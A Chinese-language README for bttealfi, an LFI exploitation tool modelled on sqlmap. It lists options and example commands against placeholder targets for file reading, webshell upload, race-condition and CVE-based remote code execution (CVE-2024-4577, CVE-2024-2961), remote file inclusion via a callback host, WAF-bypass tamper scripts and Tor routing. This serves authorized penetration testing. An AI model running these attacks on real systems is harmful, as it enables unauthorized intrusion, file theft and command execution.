本專案採用 GNU 通用公共授權 v2.0 (GPLv2) 授權。
詳情請參閱"LICENSE.txt"文件。

當前版本為 `v3.0#beta.19`，有關更新日誌，請參閱 `ChangeLog.md`。

<div align="center">

# bttealfi
![](data/img/logo.png)

</div>



bttealfi 是一款開源滲透測試工具，可自動偵測並利用LFI漏洞，有豐富的參數，他使用一些內文檢測技術來嘗試挖掘潛在弱點，並且使用了與sqlmap相似的參數，如果滲透測試人員非常了解LFI弱點，您可以利用CVE-2024-4577來列舉文件(如果因WAF導致無法RCE)，或者具有SQL注入到LFI的權限，此工具可節省部分時間在列舉或下載文件，使其進一步洩漏目標資訊與弱點。

# 截圖
![](data/img/bttealfi_screenshot.png)

# 安裝

`git clone https://github.com/BTtea/BTteaLFI.git`

僅支援 Python 3.x 版本

# 使用

```
$ python bttealfi.py -h

     / ┳┓┏┳┓     ┓ ┏┓┳  v3.0#beta.19
    /  ┣┫ ┃ ╋┏┓┏┓┃ ┣ ┃
 . /   ┻┛ ┻ ┗┗ ┗┻┗┛┻ ┻  https://github.com/BTtea/BTteaLFI

optional arguments:
  -h, --help            show this help message and exit
  -p PARAM              Specify parameters
  --skip PARAM          skip parameters

Target:
  -u URL, --url URL     input URL
  -r REQUESTFILE        Load HTTP request from a file (e.g. saved from Burp Suite)
  --data DATA           POST data
  --force-ssl           Force usage of SSL/HTTPS for requests (useful with -r)

General:
  --version             Show program's version number and exits
  -v DEBUG_LEVEL        debug information

Request:
  --method METHOD       Method
  --cookie COOKIE       cookie session
  -H HEADER, --header HEADER
                        headers
  --random-agent        Use randomly selected HTTP User-Agent header value
  --tamper TAMPER       tamper file
  --timeout Number      等待網頁回應的秒數，預設 5 秒（使用代理時自動提高至 30 秒）
  --retries Number      連線失敗重試次數，預設 5
  --proxy PROXY         使用代理（例如 --proxy "http://127.0.0.1:8080"
                        或 --proxy "socks5://127.0.0.1:9050"）
  --proxy-cred CRED     代理認證（username:password）
  --proxy-file FILE     從檔案載入代理清單（輪替使用）
  --tor                 透過 Tor 匿名網路（預設 SOCKS5 127.0.0.1:9050）
  --tor-port PORT       設定 Tor 代理埠（預設 9050）
  --tor-type TYPE       設定 Tor 代理類型：SOCKS4、SOCKS5、HTTP（預設 SOCKS5）
  --check-tor           確認 Tor 是否正常運作

Testing:
  --prefix PREFIX       Specify prefix
  --suffix SUFFIX       Specify suffix
  --technique TECHNIQUE
                        Specify testing techniques: AP, RP, PHP_F, ST, WRAP, RFI, SSRF, GOP, RC, SUP, PEAR, CGI
  --skip-technique TECHNIQUE
                        跳過指定的測試技術（例如 --skip-technique AP,ST）。
                        與 --technique 互斥
  --php-wrap PHP_WRAP   'php://filter' 的預設測試關鍵字
  --suffix-ext SUFFIX_EXT
                        include() 自動附加的副檔名（例如 --suffix-ext .php）
  --rc-count NUMBER     Max race condition attempts for RC/SUP techniques.
                        Default: 500
  --tmp-dir DIR         自訂 RC/SUP webshell 暫存目錄
                        （例如 --tmp-dir /tmp 或 --tmp-dir C:/xampp/tmp）
  --level {1,2,3}       File type detection level. Default: 1
  --backend-app {all,php,aspx,jsp}
                        Web backend technology (php, aspx, jsp). Default: all.
  --os-shell            Prompt for an interactive OS command shell via RCE
  --web-root WEB_ROOT   Web document root path for webshell upload (e.g. /var/www/html).
                        Auto-detected if omitted
  --direct-pwn          Skip webshell upload and use direct command execution mode (CVE-2024-2961)
  --lfi-shell           Prompt for an interactive LFI shell
  --move Number         Number of path traversal levels, default is 8
  --path-depth Number   Traversal range for testing LFI path depth, default is 0
  --st-range MAX-MIN    Suffix truncation test range (e.g. 4096-3900).
                        Default: 4096-4000 for Linux, 256-100 for Windows
  --phpinfo URL         URL of a phpinfo() page on the target for race
                        condition attacks (e.g. http://target/info.php)
  --phpinfo-req FILE    載入 phpinfo 的原始 HTTP 請求檔案（Burp Suite 格式）。
                        當 phpinfo 需要 POST 參數或自訂標頭時使用
  --callback-host HOST  Your IP/hostname reachable from the target for
                        out-of-band RFI/SSRF detection (e.g. 192.168.1.100)
  --callback-port PORT  Fixed port for the SSRF callback listener.
                        Default: random port in 49152-65535
  --callback-timeout SECONDS
                        RFI/SSRF 回呼等待秒數。預設：5
  --skip-xss            Skip XSS payload testing
  --test-skip Prompt    Skip payload tests for the specified prompt.

Detection:
  --detect-prefix DETECT_PREFIX
                        Context prefix for LFI file output
  --detect-suffix DETECT_SUFFIX
                        Context suffix for LFI file output
  --dump                Convert text output into a download

Output / Session:
  --batch               Never ask for user input, use the default behavior
  --answer ANSWER       Set predefined answers (e.g. "quit=N,follow=N")
  --flush-session       Flush all session files for current domain
  --flush-current-session
                        Flush the session file for the current URL path and parameters only
  --fresh-queries       Run scan without loading or saving session data

Miscellaneous:
  --os OS type          Specify the backend operating system
```

* 基本參數，注入點請用'*'標記

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch`

  * POST

    `python bttealfi.py -u "http://target/vuln.php" --data "page=*" --batch`
  
  * JSON

    `python bttealfi.py -u "http://target/vuln.php" --data '{"page":"*"}' --batch`

* 清除該域名下的所有 session 紀錄

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch --flush-session`

* 僅清除當前 URL 路徑與參數的 session 紀錄

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch --flush-current-session`

* 僅測試不讀取也不儲存 session 資料（同 sqlmap 的 `--fresh-queries`）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch --fresh-queries`

* 你可以加上 -v 參數來設定顯示的訊息詳細內容 [0-6]

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3`

* 你可以透過參數--move來設置路徑移動的深度，預設為8

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --move 8`

  如果你已經知道路徑深度，不想遍歷，可以使用 `--path-depth`。所有技術（RC、SUP、ST、PEAR、os-shell）都會自動套用此深度

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --path-depth 3`

* 你可以使用--test-skip 來指定提示訊息來跳過不想測試的負載，例如info中出現passwd或relative path access的訊息

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --test-skip "passwd,relative path access"`

* 你可以透過新增前後綴來自定義注入的payload

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --prefix "test/" --suffix "%00"`

* 如果目標存在WAF或者過濾器，可以使用參數 --tamper 來飲用以定義的繞過腳本，你也可以自己根據規則撰寫並使工具引用，如須繞過多種規則也可以將腳本用逗號隔開一起使用(腳本轉換使用先進先出)

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --tamper dotslashobfuscate,base64encode`

* 當你成功利用目標並列出payload時，可以使用 --lfi-shell 參數來方便列舉目標系統上的檔案

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --lfi-shell`

  如果目標的回應訊息太多多餘資訊，影響原本獲取的文件內容，可配合使用 --detect-prefix 與 --detect-suffix 來指定要捕捉的內容範圍

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --lfi-shell --detect-prefix "內容前綴" --detect-suffix "內容後綴"`

  如果不需要顯示內容，或者你可能只是要下載一些二進制文件，可以配合使用 --dump 參數來將輸入的檔案自動儲存至本地

  `python bttealfi.py -u "http://target/vuln.php?page=*" --batch -v 3 --lfi-shell --dump`

* 載入 Burp Suite 匯出的 raw HTTP request 檔案

  `python bttealfi.py -r request.txt --batch`

  強制使用 HTTPS：

  `python bttealfi.py -r request.txt --force-ssl --batch`

* 指定測試技術

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique RFI,SSRF --callback-host 192.168.1.100 --batch`

* 跳過指定的測試技術（與 `--technique` 互斥）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --skip-technique AP,ST --batch`

* 調整 RFI/SSRF 回呼等待時間（預設 5 秒）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique RFI,SSRF --callback-host 192.168.1.100 --callback-timeout 10 --batch`

* 自訂後綴截斷測試範圍

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique ST --st-range 4096-3900 --batch`

* 僅測試 PHP wrappers

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique WRAP --batch`

* 條件競爭攻擊（需要 phpinfo 頁面）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique RC --batch`

* Session Upload Progress 條件競爭（不需要 `--phpinfo`）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique SUP --batch`

  搭配 phpinfo 自動偵測 session 設定：

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique SUP --batch`

* 當 phpinfo 需要 POST 參數或自訂標頭時（Burp Suite 原始請求檔案）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo-req phpinfo.req --technique RC --batch`

* 調整 RC/SUP 技術的最大競爭次數

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique RC --rc-count 500 --batch`

* 利用 pearcmd.php（需要 PHP Docker 且 register_argc_argv=On）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique PEAR --batch`

  config-create 方式不需要外連；install 方式需要 `--callback-host`：

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique PEAR --callback-host 192.168.1.100 --batch`

* 測試 PHP CGI 參數注入（CVE-2012-1823 / CVE-2024-4577）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --technique CGI --batch`

* 透過 RCE 取得互動式 OS 命令 shell

  `python bttealfi.py -u "http://target/vuln.php?page=*" --os-shell --batch`

  指定 webshell 上傳的網站根目錄路徑：

  `python bttealfi.py -u "http://target/vuln.php?page=*" --os-shell --web-root /var/www/html --batch`

* 跳過 webshell 上傳，直接使用命令執行模式（CVE-2024-2961）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --os-shell --direct-pwn --batch`

* 透過代理傳輸流量（HTTP/SOCKS4/SOCKS5，相容 Burp Suite）

  `python bttealfi.py -u "http://target/vuln.php?page=*" --proxy "http://127.0.0.1:8080" --batch`

  使用代理認證：

  `python bttealfi.py -u "http://target/vuln.php?page=*" --proxy "http://proxy:8080" --proxy-cred "user:pass" --batch`

  從檔案載入代理清單（輪替使用）：

  `python bttealfi.py -u "http://target/vuln.php?page=*" --proxy-file proxies.txt --batch`

* 透過 Tor 匿名網路傳輸流量

  `python bttealfi.py -u "http://target/vuln.php?page=*" --tor --check-tor --batch`

  自訂 Tor 埠號與代理類型：

  `python bttealfi.py -u "http://target/vuln.php?page=*" --tor --tor-port 9150 --tor-type SOCKS5 --batch`

* 指定 RC/SUP webshell 暫存目錄

  `python bttealfi.py -u "http://target/vuln.php?page=*" --phpinfo http://target/info.php --technique RC --tmp-dir /tmp --batch`

# 一些演示截圖
#### 使用除錯參數
![](data/img/debug.png)

#### 自定義前後綴
![](data/img/prefix_suffix.png)

#### 使用`--lfi-shell`參數來快速遍歷檔案內容
![](data/img/lfi_shell.png)

#### 使用`--detect-prefix`來定義前綴用以限制捕捉的內容，並使用`--dump`來將取得的內容儲存在本地(不顯示)，並且使用`--answer`來定義有出現提問時來指定所選的回應
![](data/img/lfi_shell_detect_prefix_dump_answer.png)


# 心得筆記
sqlmap 真的是一個完美且優秀的工具，使我在透上工作變化的便利且快速，然而卻沒有一個針對 LFI 的自化工具真正讓我覺得好用，並且我也厭厭倦了每次發現 LFI 的弱點都需要重新設計利用，因此，我開發的這個專案並根據自身經驗，參考sqlmap的運行機制，每完成一個功能就越來越覺得 sqlmap 是一個真正厲害且優秀的工具。

~~然而，此專案與非我預期的結果，有很多我想實現，但尚未實現進階的功能（皆因自身程式設計經驗不足所導致後期程式碼困難以保護），事情上，我將計劃備進階第四次重構😉~~

已於2026/12/08使用claude Opus 4.6協助維護，專案的維護與開發取得巨大的進展。


# 未來開發目標
* ~~重構程式碼並將可以模組化的功能以及冗長的寫法進行優化~~ ✅ v3.0#beta.01
* ~~新增4096(linux)與256(windows)後綴截斷測試技術~~ ✅ v3.0#beta.03
* ~~新增RFI，SSRF測試技術~~ ✅ v3.0#beta.03
* ~~新增各種包裝器偵測技術~~ ✅ v3.0#beta.03
* ~~新增參數 -r~~ ✅ v3.0#beta.03
* ~~新增參數 --phpinfo~~ ✅ v3.0#beta.04
* ~~新增關鍵參數 --os-shell~~ ✅ v3.0#beta.05
* ~~--os-shell功能衍伸~~ ✅ v3.0#beta.06：
  * ~~可根據所有已檢測到的技術進行每種技術的RCE利用~~ ✅ v3.0#beta.05
  * ~~新增pearcmd.php的偵測與利用~~ ✅ v3.0#beta.05
  * ~~新增CVE-2012-1823的偵測與利用~~ ✅ v3.0#beta.05
  * ~~新增CVE-2024-4577的偵測與利用~~ ✅ v3.0#beta.05
  * ~~新增CVE-2024-2961的偵測與利用~~ ✅ v3.0#beta.06（完整堆利用 + 三層策略）
  * ~~新增phpinfo.php的條件競爭利用~~ ✅ v3.0#beta.04
  * ~~新增Session Upload Progress的條件競爭利用~~ ✅ v3.0#beta.04
* ~~將 `os_shell.py` 拆分為模組化 `lib/os_shell/` 套件~~ ✅ v3.0#beta.17
* ~~建立連線抽象層（`lib/connection.py`）以支援未來代理/Tor 功能~~ ✅ v3.0#beta.17
* ~~多函數 RCE 備援（`disable_functions` 繞過）~~ ✅ v3.0#beta.16
* ~~新增代理支援（`--proxy`、`--proxy-cred`、`--proxy-file`）~~ ✅ v3.0#beta.18
* ~~新增 Tor 支援（`--tor`、`--tor-port`、`--tor-type`、`--check-tor`）~~ ✅ v3.0#beta.18


# 致謝
* 感謝`onefiresticks`協助指導程式碼架構設計
* 感謝`fzwww`協助優化部分源碼
* 感謝`r888800009`協助指導第四次重構模組化建議